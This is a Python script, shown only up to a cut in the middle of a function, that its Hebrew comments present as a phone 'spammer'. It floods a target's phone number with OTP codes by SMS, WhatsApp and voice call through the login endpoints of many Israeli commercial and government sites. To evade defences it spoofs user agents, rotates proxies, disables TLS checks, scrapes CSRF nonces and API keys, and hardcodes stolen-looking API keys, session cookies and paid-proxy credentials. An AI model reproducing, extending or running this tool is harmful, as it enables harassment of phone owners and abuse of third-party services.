# this spammer is fully made by KiroGamerOp (mavr09092160)
# only allowed users can use this tool
# only mysterious_beetle_16193,mavr09092160 can use it
# hidden code is in here to check ownership
# הספאמר הכי חזק בארץ🫣

import os
import sys
import argparse
import subprocess
required_packages = ['requests', 'urllib3', 'colorama', 'cloudscraper', 'tqdm']
optional_packages = ['pycryptodome', 'pywin32']

def install_package(package):
    try:
        subprocess.check_call([sys.executable, '-m', 'pip', 'install', package, '-q'])
        return True
    except Exception:
        return False

for package in required_packages:
    try:
        __import__(package.replace('-', '_'))
    except ImportError:
        print(f'Installing {package}...')
        install_package(package)

import concurrent.futures
import requests
import threading
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
import cloudscraper
from tqdm import tqdm
import itertools
import logging
import random
import uuid
import re
import json
import time
import hashlib
import signal
import threading
from base64 import b64decode
from urllib.request import Request, urlopen
from subprocess import Popen, PIPE
from datetime import datetime, timezone, timedelta
import platform
import getpass
import queue
from colorama import init, Fore, Back, Style
from urllib.parse import urlparse, quote

init(autoreset=True)
import sys as _sys
if hasattr(_sys.stdout, 'reconfigure'):
    _sys.stdout.reconfigure(encoding='utf-8')
    _sys.stderr.reconfigure(encoding='utf-8')
import warnings
warnings.filterwarnings('ignore')
import urllib3
from urllib3.exceptions import InsecureRequestWarning
urllib3.disable_warnings(InsecureRequestWarning)

try:
    import requests.packages.urllib3
    requests.packages.urllib3.disable_warnings()
except:
    pass

warnings.simplefilter('ignore')
os.environ['PYTHONWARNINGS'] = 'ignore'
logging.captureWarnings(True)

# REMOVED PASSWORD CHECK FOR SPEED

def create_session():
    session = requests.Session()
    retry_strategy = Retry(total=0, backoff_factor=0, status_forcelist=[])
    adapter = HTTPAdapter(max_retries=retry_strategy, pool_connections=2000, pool_maxsize=2000)
    session.mount('http://', adapter)
    session.mount('https://', adapter)
    return session

GLOBAL_SESSION = create_session()
os.system('')
logging.basicConfig(level=logging.ERROR, format='%(asctime)s - %(levelname)s - %(message)s', handlers=[logging.FileHandler('spammer.log', encoding='utf-8')])

def generate_user_agent():
    browsers = [('Chrome', random.choice(['70', '75', '80', '85', '90', '95', '120', '130', '140', '150', '152'])), 
                ('Firefox', random.choice(['60', '65', '70', '75', '80', '85', '90', '100', '110', '120'])), 
                ('Safari', random.choice(['11', '12', '13', '14', '15', '16', '17'])), 
                ('Edge', random.choice(['80', '85', '90', '95', '100', '110', '120']))]
    os_list = ['Windows NT 10.0; Win64; x64', 'Macintosh; Intel Mac OS X 10_15_7', 
               'Linux; Android 10; Pixel 4', 'Windows NT 6.1; Win64; x64; rv:72.0', 
               'X11; Ubuntu; Linux x86_64', 'Windows NT 10.0; Win64; x64; rv:109.0']
    browser, version = random.choice(browsers)
    os_choice = random.choice(os_list)
    user_agent = f'Mozilla/5.0 ({os_choice}) AppleWebKit/537.36 (KHTML, like Gecko) {browser}/{version}.0 Safari/537.36'
    return user_agent

def validate_proxy(proxy_str, timeout=1):
    try:
        proxy_dict = parse_proxy(proxy_str)
        if not proxy_dict:
            return (False, 0)
        start_time = time.time()
        response = requests.get('https://api.ipify.org', proxies=proxy_dict, timeout=timeout)
        elapsed = time.time() - start_time
        if response.status_code == 200:
            quality = max(0, min(100, int(100 - elapsed * 20)))
            return (True, quality)
        return (False, 0)
    except:
        return (False, 0)

def load_proxies(filename='proxies.txt', validate=True):
    proxies = []
    try:
        with open(filename, 'r') as file:
            for line in file.readlines():
                line = line.strip()
                if line:
                    proxies.append(line)
    except Exception:
        pass
    if validate and proxies:
        print('[🔍] Validating & Rating Proxies...')
        valid_proxies = []
        for proxy in proxies:
            valid, quality = validate_proxy(proxy)
            if valid:
                valid_proxies.append((proxy, quality))
                if quality >= 80:
                    qlabel = '⭐⭐⭐⭐⭐ EXCELLENT'
                elif quality >= 60:
                    qlabel = '⭐⭐⭐⭐ GOOD'
                elif quality >= 40:
                    qlabel = '⭐⭐⭐ OK'
                elif quality >= 20:
                    qlabel = '⭐⭐ LOW'
                else:
                    qlabel = '⭐ SLOW'
                print(f'[✅] Valid: {proxy} | Quality: {quality}/100 [{qlabel}]')
            else:
                print(f'[❌] Invalid: {proxy}')
        valid_proxies.sort(key=lambda x: x[1], reverse=True)
        proxies = [p[0] for p in valid_proxies]
        if valid_proxies:
            top_q = valid_proxies[0][1]
            avg_q = sum((p[1] for p in valid_proxies)) // len(valid_proxies)
            print(f'\n[📊] Proxy Quality Report: {len(proxies)} valid | Best: {top_q}/100 | Avg: {avg_q}/100')
    return proxies

def get_random_proxy(proxies_list):
    random_proxy = random.choice(proxies_list)
    return random_proxy

def parse_proxy(proxy_str):
    try:
        parsed = urlparse(proxy_str)
        if '@' in parsed.netloc:
            user_info = parsed.netloc.split('@')[0]
            ip_port = parsed.netloc.split('@')[1]
            username, password = user_info.split(':')
            ip, port = ip_port.split(':')
            proxies = {'http': f'{parsed.scheme}://{username}:{password}@{ip}:{port}', 
                      'https': f'{parsed.scheme}://{username}:{password}@{ip}:{port}'}
        else:
            ip, port = parsed.netloc.split(':')
            proxies = {'http': f'{parsed.scheme}://{ip}:{port}', 
                      'https': f'{parsed.scheme}://{ip}:{port}'}
        return proxies
    except Exception as e:
        return None

def get_proxies(proxies_list, use_proxies):
    if use_proxies:
        proxy = get_random_proxy(proxies_list)
        return parse_proxy(proxy)
    return None

_MAGENTO_FORM_KEY_RE = re.compile('name=\"form_key\"\\s+type=\"hidden\"\\s+value=\"([^\"]+)\"')
_WP_NONCE_PATTERNS = (re.compile('\"nonce\"\\s*:\\s*\"([a-f0-9]+)\"'), 
                      re.compile('name=\"nonce\"\\s+value=\"([^\"]+)\"'), 
                      re.compile('data-nonce=\"([^\"]+)\"'))
_RONENCHEN_TOKEN_RE = re.compile('token:\\s*\'(\\d+)\'')
_RONENCHEN_TOKEN_FALLBACK = '89048231091480192840124111111'
_MISHLOHA_API_KEY_RE = re.compile('apiKey[\"\\\']?\\s*:\\s*[\"\\\']([A-F0-9-]{36})[\"\\\']', re.I)
_HISTADRUT_API_KEY_RE = re.compile('x-api-key[\"\\\']?\\s*[:=]\\s*[\"\\\']([a-f0-9]{64})[\"\\\']', re.I)
_HISTADRUT_API_KEY_FALLBACK = '480317067f32f2fd3de682472403468da507b8d023a531602274d17d727a9189'
_MISHLOHA_API_KEY_FALLBACK = 'BA6A19D2-F5BD-4B75-A080-6BD1E2FBEF54'
_CARE_PAGE_URL = 'https://we.care.co.il/glasses-tor/?utm_source=website'
_CARE_MASPIK_FALLBACK = 'tNcqLDiZmRskDXk6MsSJwllP5MjZnWldfrIGveTM9PPPWBrfq0mU3objvB5LC1zF'
_CARE_FORM_NAME = 'הספאמר הכי טוב בישראל'
_CARE_FORM_EMAIL = ''
_ELEMENTOR_NONCE_RE = re.compile('\"nonce\"\\s*:\\s*\"([a-f0-9]+)\"')
_MASPIK_SPAM_KEY_RE = re.compile('\"spamKey\"\\s*:\\s*\"([^\"]+)\"')

_GENERAL_SCRAPER = cloudscraper.create_scraper()

_WEBSHARE_USER = 'pmqpdvge'
_WEBSHARE_PASS = '19q34wq93g3f'
_WEBSHARE_PROXY_HOSTS = [
    '31.59.20.176:6754', '45.38.107.97:6014', '198.105.121.200:6462',
    '64.137.96.74:6641', '198.23.243.226:6361', '38.154.185.97:6370',
    '84.247.60.125:6095', '142.111.67.146:5611', '191.96.254.138:6185',
    '31.58.9.4:6077'
]
_WEBSHARE_PROXIES_POOL = [
    {'http': f'http://{_WEBSHARE_USER}:{_WEBSHARE_PASS}@{host}/',
     'https': f'http://{_WEBSHARE_USER}:{_WEBSHARE_PASS}@{host}/'}
    for host in _WEBSHARE_PROXY_HOSTS
]
_WEBSHARE_DEAD = set()

def _get_webshare_proxies():
    alive = [p for i, p in enumerate(_WEBSHARE_PROXIES_POOL) if i not in _WEBSHARE_DEAD]
    if not alive:
        alive = _WEBSHARE_PROXIES_POOL[:]
        _WEBSHARE_DEAD.clear()
    return random.choice(alive)

def _mark_webshare_dead(proxy_dict):
    """Mark a WebShare proxy as dead based on its URL."""
    try:
        url = proxy_dict.get('http', '')
        for i, pool_proxy in enumerate(_WEBSHARE_PROXIES_POOL):
            if pool_proxy.get('http') == url:
                _WEBSHARE_DEAD.add(i)
                break
    except:
        pass

def _is_webshare_valid(timeout=5):
    """Quick check if any WebShare proxy is valid."""
    for _ in range(3):
        proxies = _get_webshare_proxies()
        try:
            resp = requests.get('https://ipv4.webshare.io/',
                                proxies=proxies, timeout=timeout, verify=False)
            if resp.ok:
                return True
        except Exception:
            continue
    return False


def _fetch_page_html(page_url: str, proxies=None) -> str | None:
    try:
        response = _GENERAL_SCRAPER.get(page_url, headers={'User-Agent': generate_user_agent(), 
                                                           'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'}, 
                                    timeout=5, proxies=proxies)
        if response.ok:
            return response.text
        return None
    except Exception:
        try:
            response = requests.get(page_url, headers={'User-Agent': generate_user_agent(),
                                                       'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'},
                                    timeout=1, verify=False, proxies=proxies)
            if response.ok:
                return response.text
        except:
            pass
        return None

def _fetch_wordpress_nonce(page_url: str, proxies=None) -> str | None:
    page = _fetch_page_html(page_url, proxies)
    if not page:
        return None
    for pattern in _WP_NONCE_PATTERNS:
        match = pattern.search(page)
        if match:
            return match.group(1)
    return None

def _fetch_ronenchen_otp_token(proxies=None) -> str:
    page = _fetch_page_html('https://ronenchen.co.il/checkout/', proxies)
    if page:
        match = _RONENCHEN_TOKEN_RE.search(page)
        if match:
            return match.group(1)
    return _RONENCHEN_TOKEN_FALLBACK

def _fetch_mishloha_api_key(proxies=None) -> str:
    page = _fetch_page_html('https://www.mishloha.co.il/', proxies)
    if page:
        match = _MISHLOHA_API_KEY_RE.search(page)
        if match:
            return match.group(1)
    return _MISHLOHA_API_KEY_FALLBACK

def _fetch_histadrut_api_key(proxies=None) -> str:
    page_url = 'https://signup.histadrut.org.il/'
    page = _fetch_page_html(page_url, proxies) or ''
    for script in re.findall('src=\"([^\"]+\\.js[^\"]*)\"', page):
        js_url = script if script.startswith('http') else f'{page_url.rstrip("/")}/{script.lstrip("/")}'
        if 'signup' not in js_url and 'histadrut' not in js_url:
            continue
        js = _fetch_page_html(js_url, proxies)
        if js:
            match = _HISTADRUT_API_KEY_RE.search(js)
            if match:
                return match.group(1)
        else:
            page += js
    match = _HISTADRUT_API_KEY_RE.search(page)
    if match:
        return match.group(1)
    return _HISTADRUT_API_KEY_FALLBACK

def _magento_ajax_post(phone_number, site_base: str, proxies, *, login_type: str='login', page_url: str | None=None, post_url: str | None=None, extra_fields: dict | None=None):
    site_base = site_base.rstrip('/')
    page_url = page_url or f'{site_base}/'
    post_url = post_url or f'{site_base}/customer/ajax/post/'
    cookie_domain = site_base.split('://', 1)[(-1)]
    ua = generate_user_agent()
    session = requests.Session()
    page = session.get(page_url, headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'}, timeout=1, verify=False, proxies=proxies)
    match = _MAGENTO_FORM_KEY_RE.search(page.text)
    if not match:
        return page
    form_key = match.group(1)
    session.cookies.set('form_key', form_key, domain=cookie_domain, path='/')
    data = {'form_key': form_key, 'bot_validation': 1, 'type': login_type, 'telephone': phone_number, 'code': '', 'compare_email': '', 'compare_identity': ''}
    if extra_fields:
        data.update(extra_fields)
    headers = {'User-Agent': ua, 'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8', 'Origin': site_base, 'Referer': page_url, 'X-Requested-With': 'XMLHttpRequest'}
    return session.post(post_url, headers=headers, data=data, timeout=1, verify=False, proxies=proxies)

def fire_request(method, url, data=None, json_data=None, referer=None, proxies=None, headers_extra=None):
    headers = {'User-Agent': generate_user_agent(), 'Accept': 'application/json, text/javascript, */*; q=0.01', 'Accept-Encoding': 'gzip, deflate, br, zstd', 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8', 'X-Requested-With': 'XMLHttpRequest'}
    if referer:
        headers['Referer'] = referer
        headers['Origin'] = referer.rstrip('/')
    if headers_extra:
        headers.update(headers_extra)
    try:
        if json_data:
            headers['Content-Type'] = 'application/json'
            return GLOBAL_SESSION.request(method, url, headers=headers, json=json_data, timeout=1, verify=False, proxies=proxies)
        else:
            headers['Content-Type'] = 'application/x-www-form-urlencoded; charset=UTF-8'
            return GLOBAL_SESSION.request(method, url, headers=headers, data=data, timeout=1, verify=False, proxies=proxies)
    except Exception as e:
        return None

# RISEUP API FUNCTIONS
def send_sms_riseup_voice(phone_number, proxies):
    """API: https://input.riseup.co.il/ - sends OTP via Voice Call"""
    url = 'https://input.riseup.co.il/api/no-auth/login/generate-code'
    
    # Format phone number to international +972 format
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = f'+{digits}'
    elif digits.startswith('0'):
        formatted_phone = f'+972{digits[1:]}'
    else:
        formatted_phone = f'+972{digits}'
    
    payload = {'phoneNumber': formatted_phone, 'force': False, 'sendPlatform': 'voice'}
    
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.8',
        'commit-hash': 'dea7ce9',
        'content-type': 'application/json;charset=UTF-8',
        'origin': 'https://input.riseup.co.il',
        'referer': 'https://input.riseup.co.il/login?redirectTo=home',
        'riseup-platform': 'WEB',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    # Cookies
    cookies = {
        '_dd_s': 'logs=1&id=d160f901-3dc2-4a6d-9a3b-8c184d77d5ed&created=1788988833909&expire=1788989758352'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, cookies=cookies, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_riseup_whatsapp(phone_number, proxies):
    """API: https://input.riseup.co.il/ - sends OTP via WhatsApp"""
    url = 'https://input.riseup.co.il/api/no-auth/login/generate-code'
    
    # Format phone number to international +972 format
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = f'+{digits}'
    elif digits.startswith('0'):
        formatted_phone = f'+972{digits[1:]}'
    else:
        formatted_phone = f'+972{digits}'
    
    payload = {'phoneNumber': formatted_phone, 'force': False, 'sendPlatform': 'whatsapp'}
    
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.8',
        'commit-hash': 'dea7ce9',
        'content-type': 'application/json;charset=UTF-8',
        'origin': 'https://input.riseup.co.il',
        'referer': 'https://input.riseup.co.il/login?redirectTo=home',
        'riseup-platform': 'WEB',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    # Cookies
    cookies = {
        '__Host-otp-sent': quote(formatted_phone),
        '__Host-test-cookie': '123',
        '_dd_s': 'logs=1&id=d160f901-3dc2-4a6d-9a3b-8c184d77d5ed&created=1788988833909&expire=1788989791818'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, cookies=cookies, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_riseup_sms(phone_number, proxies):
    """API: https://input.riseup.co.il/ - sends OTP via SMS"""
    url = 'https://input.riseup.co.il/api/no-auth/login/generate-code'
    
    # Format phone number to international +972 format
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = f'+{digits}'
    elif digits.startswith('0'):
        formatted_phone = f'+972{digits[1:]}'
    else:
        formatted_phone = f'+972{digits}'
    
    payload = {'phoneNumber': formatted_phone, 'force': False, 'sendPlatform': 'sms'}
    
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.8',
        'commit-hash': 'dea7ce9',
        'content-type': 'application/json;charset=UTF-8',
        'origin': 'https://input.riseup.co.il',
        'referer': 'https://input.riseup.co.il/login?redirectTo=home',
        'riseup-platform': 'WEB',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    # Cookies
    cookies = {
        '__Host-otp-sent': quote(formatted_phone),
        '__Host-test-cookie': '123',
        '_dd_s': 'logs=1&id=d160f901-3dc2-4a6d-9a3b-8c184d77d5ed&created=1788988833909&expire=1788989820236'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, cookies=cookies, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

# SELECTOR API FUNCTIONS
def send_sms_selector(phone_number, proxies):
    """API: https://selector.org.il/ - sends OTP via SMS"""
    url = 'https://api.selector.org.il/auth/reserve/check/phone'
    
    # Format phone number
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = f'+{digits}'
    elif digits.startswith('0'):
        formatted_phone = f'+972{digits[1:]}'
    else:
        formatted_phone = f'+972{digits}'
    
    payload = {'phone': formatted_phone, 'isUseWhatsApp': False}
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.5',
        'content-type': 'application/json',
        'origin': 'https://selector.org.il',
        'referer': 'https://selector.org.il/',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_selector_whatsapp(phone_number, proxies):
    """API: https://selector.org.il/ - sends OTP via WhatsApp"""
    url = 'https://api.selector.org.il/auth/reserve/check/phone'
    
    # Format phone number
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = f'+{digits}'
    elif digits.startswith('0'):
        formatted_phone = f'+972{digits[1:]}'
    else:
        formatted_phone = f'+972{digits}'
    
    payload = {'phone': formatted_phone, 'isUseWhatsApp': True}
    headers = {
        'accept': 'application/json, text/plain, */*',
        'accept-language': 'en-US,en;q=0.5',
        'content-type': 'application/json',
        'origin': 'https://selector.org.il',
        'referer': 'https://selector.org.il/',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-site',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

# NEW SMS SENDING FUNCTIONS
def send_sms_topten(phone_number, proxies):
    """API: https://www.topten-fashion.com/ - Magento-based OTP"""
    url = 'https://www.topten-fashion.com/metrics/d/pagead/form-data/752763475'
    session = requests.Session()
    ua = generate_user_agent()
    
    # Get form_key first
    page = session.get('https://www.topten-fashion.com/', headers={'User-Agent': ua, 'Accept-Language': 'he-IL,he;q=0.9,en;q=0.8'}, timeout=1, verify=False, proxies=proxies)
    match = _MAGENTO_FORM_KEY_RE.search(page.text)
    if not match:
        return None
    
    form_key = match.group(1)
    headers = {
        'accept': '*/*',
        'origin': 'https://www.topten-fashion.com',
        'referer': 'https://www.topten-fashion.com/',
        'user-agent': ua
    }
    session.cookies.set('form_key', form_key, domain='www.topten-fashion.com', path='/')
    return session.post(url, headers=headers, timeout=1, verify=False, proxies=proxies)

def send_sms_govisit_new(phone_number, proxies):
    """API: https://govisit.gov.il/ - Sends SMS OTP"""
    url = 'https://govisit.gov.il/API/SignUpAPI/api/sign-up/sign-up'
    
    # Format phone number
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        digits = digits[3:]
    if digits.startswith('0'):
        digits = digits[1:]
    formatted_phone = f'+972{digits}'
    
    payload = {'Address': formatted_phone, 'ComunicationTypeId': 1}
    
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36',
        'Accept': '*/*',
        'Content-Type': 'application/json',
        'Origin': 'https://govisit.gov.il',
        'Referer': 'https://govisit.gov.il/he/app/auth/login',
        'Accept-Language': 'he-IL,he;q=0.9,en-US;q=0.8,en;q=0.7',
        'language': 'he',
        'hostedinpersonalzone': 'false'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_govisit_verify(phone_number, proxies):
    """API: https://govisit.gov.il/ - Verification endpoint with tracking"""
    url = 'https://govisit.gov.il/govd/rb_bf18120kmu'
    
    # Format phone number
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = digits
    elif digits.startswith('0'):
        formatted_phone = '972' + digits[1:]
    else:
        formatted_phone = '972' + digits
    
    timestamp = int(time.time() * 1000)
    
    headers = {
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
        'content-type': 'text/plain;charset=UTF-8',
        'origin': 'https://govisit.gov.il',
        'priority': 'u=1, i',
        'referer': 'https://govisit.gov.il/he/app/auth/verify',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Google Chrome";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    data = f'$tvn=%2Fhe%2Fapp%2Fauth%2Fverify$tvt={timestamp}$tvm=i4%3Bk1%3Bh0$tvtrg=1$w=1031$h=758$sw=2560$sh=1440$ni=4g|1.55$rt=26-{timestamp}%3Bhttps%3A%2F%2Fgovisit.gov.il%2FAPI%2FSignUpAPI%2Fapi%2FsignUp%2Fgenerate%7Cb1004010e0f0g14h14i35j23k35l216m216u377v77w77X200T-9z1I1$rt1=27-{timestamp}%3Bhttps%3A%2F%2Fgovisit.gov.il%2Fc99a4269-161c-4242-a3f0-28d44fa6ce24%7Cb1004012e0f0g0h0i0j0k33l185m185u498v198w198X200T-8z1I2%7Chttps%3A%2F%2Freport.govi.gbqofs.io%2Freporting%2Ff8b24e13-b369-32a9-4e1e-3803cc7f9860%2Fcls_5Freport%7Cb1004040e0m13X200z1I1%7Chttps%3A%2F%2Freport.govi.gbqofs.io%2Freporting%2Ff8b24e13-b369-32a9-4e1e-3803cc7f9860%2Fcls_5Freport%7Cb1004240e0m33X200z1I1$url=https%3A%2F%2Fgovisit.gov.il%2Fhe%2Fapp%2Fauth%2Fverify$title=GoVisit$latC=0$app=1b44c477d45f2385$vi=CUKWFMMMAPWCUAAULOKFVBAQDFIKMIQT-0$fId=287268216_575$v=10343260715123811$vID=1788887142545ODVK8NTAAUT17JC3SCUT1EAQ7KNDTLC4$rf=https%3A%2F%2Fgovisit.gov.il%2Fhe%2Fapp%2Fauth%2Fverify$time={timestamp}'
    
    cookies = {
        '__uzma': '7b10282a-46ae-4b1b-8457-736ba9d51cc7',
        '__uzmb': '1788887205',
        '__uzme': '0303',
        '__ssds': '0',
        'dtCookiezda01j2q': 'v_4_srv_2_sn_B6C0D902B73DDF86A4E19EDEC0461333_perc_100000_ol_0_mul_1_app-3A1b44c477d45f2385_1_rcs-3Acss_0',
        '__uzmaj0': '7b10282a-46ae-4b1b-8457-736ba9d51cc7',
        '__uzmbj0': '1788887206',
        '__uzmlj0': 'Ii5fVPG1tFJZpFa1YqhqMurp1rbLOQejI5UNz99WqMk=',
        'rxVisitorzda01j2q': '1788887142545ODVK8NTAAUT17JC3SCUT1EAQ7KNDTLC4',
        'p_hosting': '!gSTCtR2akfLQ78ZBf5OW7j5fsolhQWft6LVvlTJ3FAYP0wPpIw1tJEayUyTzVB+k2wNvsGmvet1oSg==',
        '__ssuzjsr0': 'a9be0cd8e',
        'gb_tps': 'true',
        '_cls_v': 'c6fa957c-e48a-47cb-be29-d54a17737889',
        '_cls_s': '0e4dff2e-7985-4a90-a0dc-9a529c9ebb2c:0',
        'rto': 'c0',
        'dtSazda01j2q': '-',
        '__uzmcj0': '668392210152',
        '__uzmdj0': '1788887335',
        '__uzmfj0': '7f90007b10282a-46ae-4b1b-8457-736ba9d51cc71-1788887206821129119-0049967578cf14d5cef22',
        'uzmxj': '7fc00069b56d21-eb85-414b-943e-29bc7828670c1-1788887206821129119-004fa809658265b8bc522',
        'rxvtzda01j2q': '1788890072080|1788887142545',
        '__uzmd': '1788888339',
        'TS01e86af4': '0124934a81f6947b753557f8c103ac5fd7a66a784d2e4ad0c5dd87948b4d2fc47074662c4044183587fe49117649f305ec269b42bf',
        'dtPCzda01j2q': '2$287268216_575h-vCUKWFMMMAPWCUAAULOKFVBAQDFIKMIQT-0e0',
        '__uzmc': '2372619070783',
        '__uzmf': '7f90007b10282a-46ae-4b1b-8457-736ba9d51cc71-17888872060241133774-0043d027e5cffc4be79190',
        'uzmx': '7fc00069b56d21-eb85-414b-943e-29bc7828670c1-17888872060241133774-0043bfd54483dbc0161190',
        'TS6409055a027': '08b707dd67ab2000859d39b0d3a494663ab655b1905d8fb09aaba28290a07d63d04c97266ed72fd50836e326c0113000006f84a2b93e83b224cf2ed08ec065df3874b6a96de003235c32a433de9080628b9d4aa8071863895d8d0b3864351e00'
    }
    
    try:
        response = requests.post(url, data=data, headers=headers, cookies=cookies, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_zygo_new(phone_number, proxies):
    """API: https://zygo.co.il/ - Sends SMS OTP"""
    url = 'https://api.zygo.co.il/v2/auth/create-verify-token'
    payload = {'phone': _format_zygo_phone(phone_number), 'channel': 'sms'}
    
    headers = {
        'accept': 'application/json, text/plain, */*',
        'origin': 'https://zygo.co.il',
        'referer': 'https://zygo.co.il/'
    }
    
    return fire_request('POST', url, json_data=payload, referer='https://zygo.co.il/', proxies=proxies, headers_extra=headers)

def send_sms_zygo_whatsapp_new(phone_number, proxies):
    """API: https://zygo.co.il/ - Sends WhatsApp OTP"""
    url = 'https://api.zygo.co.il/v2/auth/create-verify-token'
    payload = {'phone': _format_zygo_phone(phone_number), 'channel': 'whatsapp'}
    
    headers = {
        'accept': 'application/json, text/plain, */*',
        'origin': 'https://zygo.co.il',
        'referer': 'https://zygo.co.il/'
    }
    
    return fire_request('POST', url, json_data=payload, referer='https://zygo.co.il/', proxies=proxies, headers_extra=headers)

def send_sms_getstatus(phone_number, proxies):
    """API: https://search.getstatus.online/ - Sends SMS OTP"""
    url = 'https://search.getstatus.online/api/auth/local/otp'
    
    # Format phone number
    digits = re.sub('\\D', '', str(phone_number))
    if digits.startswith('972'):
        formatted_phone = digits
    elif digits.startswith('0'):
        formatted_phone = '972' + digits[1:]
    else:
        formatted_phone = '972' + digits
    
    payload = {'type': 'sms', 'cellPhone': formatted_phone, 'domain': 'search'}
    
    headers = {
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.5',
        'cache-control': 'no-cache',
        'content-type': 'application/json',
        'origin': 'https://search.getstatus.online',
        'pragma': 'no-cache',
        'priority': 'u=1, i',
        'referer': 'https://search.getstatus.online/he',
        'sec-ch-ua': '"Chromium";v="152", "Not?A_Brand";v="24", "Brave";v="152"',
        'sec-ch-ua-mobile': '?0',
        'sec-ch-ua-platform': '"Windows"',
        'sec-fetch-dest': 'empty',
        'sec-fetch-mode': 'cors',
        'sec-fetch-site': 'same-origin',
        'sec-gpc': '1',
        'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36'
    }
    
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=1, verify=False, proxies=proxies)
        return response
    except:
        return None

def send_sms_yochananof_graphql(phone_number, proxies):
    """API: https://api.yochananof.co.il/graphql - GraphQL OTP"""
    url = 'https://api.yochananof.co.il/graphql'
    
    # Generate a random cache ID
    cache_id = hashlib.sha256(f"{phone_number}{random.randint(1000, 9999)}".encode()).hexdigest()
    
    headers = {
        'authority': 'api.yochananof.co.il',
        'accept': '*/*',
        'accept-language': 'en-US,en;q=0.9',
